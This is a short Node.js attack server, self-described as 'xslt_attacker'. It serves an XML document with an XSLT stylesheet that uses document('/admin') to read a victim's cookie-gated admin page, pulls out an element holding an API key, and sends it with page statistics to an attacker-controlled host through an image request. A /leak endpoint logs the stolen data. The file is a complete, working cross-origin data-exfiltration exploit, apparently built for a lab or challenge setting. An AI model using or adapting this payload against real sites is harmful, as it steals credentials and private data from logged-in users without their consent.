// Serves an XML+XSLT that tries to read cookie-gated HTML5 /admin via document() and exfil via <img> (no JS).
const http = require('http')
const EXFIL = process.env.EXFIL || 'host.docker.internal:4555'

const XML =
`<?xml version="1.0"?>
<?xml-stylesheet type="text/xsl" href="/view/expl/x.xsl"?>
<root>hi</root>`

const XSL =
`<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
<xsl:output method="html"/>
<xsl:template match="/">
<html><body>
<xsl:variable name="d" select="document('/admin')"/>
<xsl:variable name="cnt" select="count($d//*)"/>
<xsl:variable name="key" select="string($d//*[local-name()='code'][@id='api-key'])"/>
<xsl:variable name="alltext" select="string($d)"/>
<p>cnt=<xsl:value-of select="$cnt"/></p>
<img>
  <xsl:attribute name="src">http://${EXFIL}/leak?cnt=<xsl:value-of select="$cnt"/>&amp;key=<xsl:value-of select="$key"/>&amp;tlen=<xsl:value-of select="string-length($alltext)"/></xsl:attribute>
</img>
</body></html>
</xsl:template>
</xsl:stylesheet>`

http.createServer((req, res) => {
  const u = new URL(req.url, 'http://x')
  if (u.pathname === '/leak') { console.log('[LEAK]', decodeURIComponent(u.search)); res.writeHead(200,{'content-type':'image/gif','content-length':'0'}); return res.end() }
  if (u.pathname === '/start') { res.writeHead(200, { 'content-type': 'application/xml' }); return res.end(XML) }
  if (u.pathname === '/x.xsl') { res.writeHead(200, { 'content-type': 'application/xml' }); return res.end(XSL) }
  res.writeHead(404); res.end()
}).listen(4555, () => console.log('xslt_attacker on :4555 EXFIL=' + EXFIL))
